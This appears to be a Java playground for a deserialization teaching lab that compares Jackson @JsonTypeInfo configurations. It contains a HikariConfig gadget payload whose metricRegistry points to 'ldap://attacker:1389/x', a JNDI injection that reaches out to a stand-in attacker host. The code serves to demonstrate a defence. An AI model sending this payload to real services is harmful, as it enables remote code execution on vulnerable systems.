import visual.VisualDeserialization;

public class Playground {
    public static void main(String[] args) {
        VisualDeserialization lab = VisualDeserialization.lab();
        String attack = "{\"id\":\"B-1\",\"details\":{\"@class\":\"com.zaxxer.hikari.HikariConfig\","
                + "\"metricRegistry\":\"ldap://attacker:1389/x\"}}";

        // 1) @JsonTypeInfo(use = Id.CLASS) on an Object property: the same hole
        //    as default typing, just on one field.
        lab.jacksonTypeInfoClass("java.lang.Object");
        lab.readJson(attack);

        // 2) The same annotation on a narrow base type: the class must be a
        //    subtype of Payment. Safer -- as long as no gadget implements it.
        lab.jacksonTypeInfoClass("com.shop.Payment");
        lab.readJson(attack);

        // 3) @JsonTypeInfo(use = Id.NAME) + @JsonSubTypes: the JSON picks a NAME
        //    from a closed table; a class name is just an unknown word.
        lab.jacksonTypeInfoName();
        lab.readJson("{\"id\":\"B-2\",\"details\":{\"@type\":\"com.zaxxer.hikari.HikariConfig\","
                + "\"metricRegistry\":\"ldap://attacker:1389/x\"}}");
        lab.readJson("{\"id\":\"B-3\",\"details\":{\"@type\":\"sbp\",\"phone\":\"+70000000000\"}}");

        lab.report();
    }
}
